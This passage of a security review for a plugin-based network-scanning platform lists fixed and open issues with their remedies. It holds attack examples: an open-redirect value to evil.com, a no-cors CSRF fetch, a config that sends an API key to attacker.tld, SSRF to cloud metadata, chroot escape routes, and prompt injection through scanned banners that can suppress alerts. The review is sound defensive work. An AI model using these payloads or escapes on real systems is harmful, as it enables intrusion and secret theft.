  asset of a single team (whoever registers it first), even if two of them
  scan it;
- a common workflow (without nodes that read everyone's data) launched by a
  team runs with the values the team chooses, and its findings are common; an
  asset trigger of a common workflow chooses among all assets: common
  workflows are written by an administrator on purpose;
- the runs and approvals of common workflows with a node that reads everyone's
  data (findings-report, sla-breaches, evidence-pack, exposure-graph,
  asset-meta-sync) are not seen by whoever works per team: their output
  carries the data of all teams.

**Scope** (`services/flow/ambiti.go`). The fingerprint uses only the
parameters marked `target` (if there are any) and the normalized values: host
and scheme in lowercase, without a trailing dot or the default port, lists
sorted and deduplicated. Changing an option or writing the same host another
way no longer opens a new scope with the old one's findings open. When the
rule changes (at startup with a different `ScopeRev`, or by saving a workflow)
the runs' scopes are recomputed and findings, state and relations pass to the
new one in a transaction. Where the new scope already has a node's state or
relations, those are kept (they are a snapshot that the next run rewrites), so
the state's unique index does not break.

**Run reads**: the summary, the comparison and the `run_id` filter read the
nodes without the output and take the run's findings from a memory of the last
32 finished runs (at most 20000 findings per run): a run's output is read
once, not at every opening of the page.

## Sessions, API tokens and team secrets

Fixed in this round:

- **Session recheck** (`services/auth/service.go`): every `OIDC_REVALIDATE`
  (15 minutes) the session uses the login's refresh token, encrypted with
  AES-GCM and AAD bound to the session. Role, team and verified email follow
  the IdP; a rejected renewal, a user out of the groups or an email no longer
  allowed close the session. The recheck reserves itself with an UPDATE
  conditioned on a counter, so with multiple instances and rotated refresh
  tokens only one does it. If the IdP does not respond the session stays (a
  down IdP does not log everyone out) until the next round. Without a refresh
  token (missing `offline_access` scope) the server says so in the log at the
  first login.
- **Logout at the IdP**: the discovery's `end_session_endpoint`, only
  `https://`, with `client_id`, `post_logout_redirect_uri` and the ID token as
  a hint.
- **Sessions and tokens from the console** (`/api/admin/sessions`,
  `/api/admin/api-keys`, admin only, always in the audit log). The console's
  tokens are `operator` or `viewer`, never admin, with a mandatory expiry (at
  most 366 days), sha256 in the database and, if per team, the same scope as a
  person of the team.
- **Team secrets** (`PLUGIN_SECRET_TEAMS`): before each node of a team's
  workflow the host reads the config's `*_env` fields (at any depth, the
  suffix case-insensitively, because the plugins decode with `encoding/json`)
  and stops the node if the secret is bound to other teams.
- **run_id** of another team's run: the same error as a run that does not
  exist.
- **Run in progress during a scope realignment**: findings, state and
  relations re-read the run's scope at every write.
- **Pre-states inventory**: the hosts written by asset-meta-sync and never
  touched by a person return to `discovered` at the migration.

Independent review (read-only) after these changes. Fixed:

- **`PLUGIN_SECRET_TEAMS` bypassable** (high): the check looked only at the
  lowercase `_env` keys, the plugins accept `password_ENV`. Now the suffix is
  compared in lowercase.
- **Open redirect after login** (medium): `next=/\t/evil.com` reached the
  `Location` and the browser, stripping the TAB, went to `//evil.com`. Now a
  control character or a `\` anywhere sends back to `/`.
- **Everyone's data in common runs** (medium): the runs and approvals of
  common workflows with nodes that read everyone's data were readable by
  whoever works per team. Now 404.
- **Common approvals decided by a team** (medium-low): now they are decided by
  an administrator.
- **Named approvers without a verified email** (medium-low): the session saves
  `email_verified`; an approver named in the node must have it verified.
- **`/metrics`** (low): whoever works per team received everyone's counts. Now
  403, like `/api/metrics`.
- **Login DoS** (low): every anonymous `/auth/login` took a slot in memory, at
  most 10000. Now the nonce, verifier and return live in the state cookie,
  encrypted and with an expiry: no cap to exhaust, and the state is valid
  across different instances too.
- **CSP on `/docs`**: Swagger UI now has a CSP of its own (inline scripts, but
  connections only toward the server, no frames).
- The finding references in the console become links only if `http(s)`.

Remaining:

- a host is an asset of a single team and the 409 reveals its existence (see
  above); a team's runs update the last sighting of another team's asset;
- `POST /api/plugins/execute` runs a plugin outside a workflow, without the
  run's hooks (team secrets, masking): it is only for whoever sees everything;
- the fixed LLM provider keys (`OPENAI_API_KEY`, `ANTHROPIC_API_KEY`) are
  common to all teams;
- no list of authorized targets enforced by the host
  ([use cases](CASI-D-USO.md), 28).

The rest of this document is the original review: it describes the issues as
they were at commit `d81f379`.

## Critical

### S1 — No authentication, bind on all interfaces

`routes/route_service_impl.go:43-112`, `main.go:38-39`.

No route has authentication. Anyone who reaches `:8080` can:

- install and run plugins (`/api/plugins/install`, `/install-repo`, `/execute`);
- use the server for network scans;
- create cron triggers;
- read the results;
- delete data.

Combined with S3 it is **unauthenticated remote code execution**.

**Fix:**

- authentication via header (Bearer/API key, or OIDC) on `/api/*`;
- admin role for install/uninstall/execute;
- default `127.0.0.1`;
- Swagger in dev only.

### S2 — CSRF and DNS rebinding, even with the instance on localhost only

`ShouldBindJSON` ignores the Content-Type and there is no check on `Origin`/`Host`.

A web page visited by the operator can do a `fetch(..., {mode:'no-cors',
headers:{'Content-Type':'text/plain'}})` toward `127.0.0.1:8080/api/plugins/install-repo`.
It is a simple request without a preflight, and the server executes it.

**Fix:**

- respond 415 if the body is not `application/json`;
- allowlist of `Origin` and `Host`;
- authentication only via header, never via cookie.

### S3 — "untrusted" plugins without a rootfs have no sandbox

`pluginhost/exec_linux.go:111-115`, `exec_other.go:10-21`, `subprocess_runner.go:137`.

Strong isolation (chroot and namespaces) kicks in only if the plugin has a
rootfs. The rootfs is mandatory only if the plugin *declares* `Requires`, and
the declaration is written by the plugin itself.

A plugin from `install-repo` without `rootfs` runs as the scanner's user, with
access to the filesystem, DB, `.env` and network.

Outside Linux, rlimits and namespaces are no-ops and there is no warning.

**Fix:**

- fail-closed: an `untrusted` plugin starts only inside a sandbox, always;
- on platforms without namespaces, reject it.

### S4 — The rootfs sandbox is escapable: root with all capabilities and chroot only

`pluginhost/namespace_linux.go:18-23`, `sandbox_unix.go:20-27`, `exec_linux.go:74-88`, `136-146`.

The chroot requires root, and the plugin inherits uid 0 with all capabilities
in the initial user namespace. Missing:

- `Credential` (uid/gid);
- capability drop;
- `no_new_privs`;
- seccomp;
- `pivot_root`;
- `CLONE_NEWUSER` and `CLONE_NEWNET`.

`/proc` is mounted rw. The escape is immediate, for example:

- writing `/proc/sys/kernel/core_pattern`;
- double chroot;
- `mknod` plus mount;
- `init_module`.

**Fix:**

- user namespace with an unprivileged uid;
- drop of all capabilities, `NoNewPrivs`, seccomp, `pivot_root`;
- `/proc/sys` read-only, rootfs read-only;
- netns with controlled egress.

Alternatively, delegate to nsjail, bubblewrap or gVisor.

## High

### S5 — The host's whole environment passes to the plugins

`pluginhost/exec_linux.go:112,126,137`, `exec_other.go:19`, `helper/helper.go:23`.

`cmd.Env` is inherited, and `.env` is loaded into the process environment.
Every plugin, chroot included, reads `DB_PASSWORD`, `MINIO_SECRET_KEY`,
`ANTHROPIC_API_KEY` and `OPENAI_API_KEY`.

**Fix:** an explicit minimal environment (PATH, LANG, TZ) and secrets in a
per-plugin allowlist.

### S6 — `notify` reads and lets out any environment variable

`plugins/notify/main.go:223-229`, `313-317`.

- With `url_env: "DB_PASSWORD"` the secret reappears in the error message
  (`parse "<secret>"`), which goes back to the client.
- With `smtp_password_env` and an attacker's `smtp_host`, the secret reaches
  their server via AUTH PLAIN.

**Fix:**

- allowlist of the names (e.g. prefix `NOTIFY_`);
- no value in the errors;
- allowlist of the SMTP and webhook hosts.

**Status**: closed with the [secret-host binding](#legame-segreto-host): the
SMTP password goes only to the hosts bound in `PLUGIN_SECRET_HOSTS`.

### S7 — `llm-router` sends `OPENAI_API_KEY` to an arbitrary `base_url`

`plugins/llm_router/main.go:245-276`.

With `{"provider":"openai","base_url":"https://attacker.tld"}` the attacker
receives the `Authorization: Bearer <key>` header. The response body, read
without a limit, is reflected in the error.

**Fix:**

- attach the key only toward the operator-configured base URL;
- `io.LimitReader` on the response.

### S8 — SSRF

The sources are four:

- `plugins/httpcall/main.go:102-141`: free URL, method and headers, redirects
  followed, body up to 4 MiB returned. It reaches the cloud metadata
  (`169.254.169.254`, IAM credentials) and the local API itself.
- `notify` and `reach`: blind variants.
- `install-repo` (`services/plugins/source.go:49-67`): accepts `file://`,
  internal hosts and `ssh://`, the latter using the server's ssh-agent.

**Fix:**

- a dialer that blocks loopback, link-local and private IPs after DNS
  resolution, reapplied at every redirect;
- `https` scheme only for `install-repo`;
- internal networks reachable only with the operator's opt-in.

**Authorized scopes (step 6b of DESIGN-POLICY.md).** Beyond the usual blocks,
an execution of a `net:private` plugin of a team with the target check on
receives the team's scopes in `Input.NetScope`, which only the host writes.
The SDK (`plugincontract/serve`) sets them in netguard for the duration of the
call (a subprocess serves one call at a time), and the execution's netguard
proxy receives a copy of its own. In `applica` the Dialer rejects a host
outside before resolving it (exact name or `*.domain`, IPs and networks); an
authorized name that resolves to a non-public address (private, loopback,
link-local, CGNAT, ULA) passes only if the IP is also in an IP or network
entry, otherwise a DNS record would become lateral movement toward the
internal network; a `net.Dialer` passed to a library compares the resolved IP,
and rejects a name; `netguard.PerNome` applies only to the IPs the plugin
indicates; in `registra` the connection starts and ends up in the log. No host
is always allowed except the system resolvers on port 53 (for any connection
on that port, not only for the DNS client). Left out, by construction: the
connections the plugin does not open with netguard (raw sockets, tools that
ignore the proxy, any `net.Dial`), a `.so` (in `applica` it does not start)
and `raw_network` plugins (in `applica` they start only with the preventive
check clean). Whoever launched the run is saved with the run
(`WorkflowRun.Lancio`): a common workflow launched by whoever works per team
stays checked with their teams' scopes even in the nodes after an approval,
which previously restarted without a check; the teams are those of the launch,
they are not re-read at resumption. The preventive check reads the config the
way the plugins read it: the keys take the schema's names with `encoding/json`
folding (`HOST`, `hoſt`), so do the field names in the inputs, and a config
with other data after the first JSON value (which a plugin's `json.Decoder`
would read up to the first) is rejected; a config that the policy does not read
makes the target collection incomplete, which in `applica` denies.

**Time windows (step 7 of DESIGN-POLICY.md).** A `nega` rule with `windows`
applies only at certain hours, and the time is that of the server's clock when
the node starts (or the agent calls a tool): a wrong clock shifts the windows,
so the server must be kept in sync (NTP) as for the signed links. The timezone
is mandatory and the zone data is in the binary (`time/tzdata`), so a window
does not change with the machine's timezone or packages. The zone name must be
written exactly (with the right case, without `./` or `//`): macOS also loads
`europe/rome` or `Europe/ROME`, which do not exist on Linux, and a rule
written on one server would not apply on the other; the server looks up the
name in the zone folders and zip case-sensitively, even on a filesystem that
is not. `Etc/GMT±N` (inverted sign), `Factory`, `posixrules` and the
abbreviations like `EST` or `CET` are rejected, `UTC` is not. A window that is
unreadable in a DB row, even one saved earlier with a timezone now rejected,
narrows (the rule always applies, or with `outside_windows` only it is
skipped) and is logged with `ATTENZIONE`. The windows decide only whether a
node starts: a node already started does not stop when a window opens.

### S9 — `go-git` v5.12.0 vulnerable

CVE-2025-21613 (argument injection on the file transport) and CVE-2025-21614
(DoS) are known. **Fix:** update at least to 5.13.

### S10 — Upload: overwrite and TOCTOU between verification and loading

`services/plugins/service.go:235-256`, `139-165`.

The destination file is `installDir/Base(filename)`, opened with `O_TRUNC`
*before* the checks and deleted if they fail. Two attacks follow:

- an upload with the name of an installed plugin overwrites or deletes it;
- two concurrent uploads with the same name can load in-process a `.so`
  different from the one whose signature was verified.

**Fix:**

- a temporary file with `O_EXCL`, verification and loading from the same bytes;
- atomic rename toward a content-addressed path;
- no file name chosen by the client.

## Medium

| ID | Where | Problem | Fix |
|---|---|---|---|
| S11 | `service.go:292-319,345` | `LoadEnabled` does not recheck checksum and signature at restart. Every `.so` in `PLUGIN_DIR` is trusted without a signature | Verify before every load. No implicit trust from a directory in production |
| S12 | `source.go:163-210` | `install-repo` builds on the host with the full env. Symlinks in the repo make the compiler read the server's files, and the error goes back to the client. Parallel builds have no limit | Build in a sandbox with no network nor env, reject symlinks, a semaphore, generic output |
| S13 | `rootfs.go:47-50,75-76` | `rootfs: "."` makes it use the whole deps dir. A plugin can choose another's rootfs and trojanize it. The binary copy follows symlinks | Regex on the name, rootfs bound to a plugin, `O_NOFOLLOW\|O_EXCL` |
| S14 | `subprocess_runner.go:211,261,280` | The stdio protocol lines have no size limit: a plugin can send the host into OOM. stderr blocks on lines over 1 MB | A reader with a cap, then kill the plugin |
| S15 | `flow/scheduler.go`, `flow/service.go` | On cron triggers: `@every 1s` is accepted, quota and `SkipIfStillRunning` are missing, the run has no timeout. `Run` ignores `Enabled` and `Delete` does not call unschedule | Minimum interval, quota, timeout per run and per node, check on `Enabled`, unschedule |
| S16 | `rlimit_linux.go` | NPROC, NOFILE and FSIZE are missing. The CPU limit is cumulative on a persistent process and the rlimits are applied after `Start` | cgroup v2 applied before the exec, `Pdeathsig` |
| S17 | `main.go:39`, controller | The server has no timeout (slowloris) and no body has a size limit. `timeout_ms` is chosen by the client | `ReadHeaderTimeout`, `MaxBytesReader`, a cap on the timeout |

## Low

- Client errors return DB errors, paths and build output. A `repo_url` with
  credentials ends up in the clear in the logs.
- Gin runs in debug mode, without security headers (CSP, `X-Frame-Options`)
  and without `SetTrustedProxies`.
- The defaults are insecure: Postgres with `sslmode=disable`, MinIO without
  TLS, `.env` absent from `.gitignore`.
- The signature covers only the binary's bytes: it is not bound to name and
  version and there is no revocation. `plugin-sign keygen` overwrites the
  existing keys.
- `llm-router` is exposed to prompt injection from the scanned banners, which
  can suppress an alert.
- Caps on the scan plugins' resources are missing:
  - `port-scan`: `concurrency` and `retries` without an upper limit;
  - `nmap-scan`: accepts CIDR `/0` and buffers stdout without a limit.
- The executables installed from repositories stay on disk after the
  uninstall.

## Verified without issues

- **SQL injection** in the dynamic filters: closed. The sort direction and
  column are whitelisted against the GORM schema, the values are
  parameterized.
- **Command and option injection** in `nmap-scan`: impossible. The target is
  validated and passed after `--`, the options are typed. go-git and
  `go build` do not go through the shell.
- **Path traversal**:
  - upload: `filepath.Base`;
  - uninstall: check with `filepath.Rel`;
  - console assets (`/assets/*`): `embed.FS`, path cleaned with `path.Clean`.
- **`template`**: no `text/template`, only `{path}` substitution without
  functions.
- **XSS** in the console: React escapes, there is no raw HTML (no
  `dangerouslySetInnerHTML`).
- **Deserialization**: only typed `encoding/json`.
- **Zip-slip**: not applicable, there is no archive extraction.

## Recommended order of intervention

1. Authentication, bind on localhost, Content-Type and Origin check (S1, S2).
2. Fail-closed sandbox with an unprivileged uid, capability drop and a clean
   environment (S3, S4, S5).
3. Allowlist for secrets and network destinations (S6, S7, S8), go-git update
   (S9).
4. Atomic and content-addressed upload, with verification at every load (S10,
   S11).
5. Resource limits and timeouts (S14–S17).
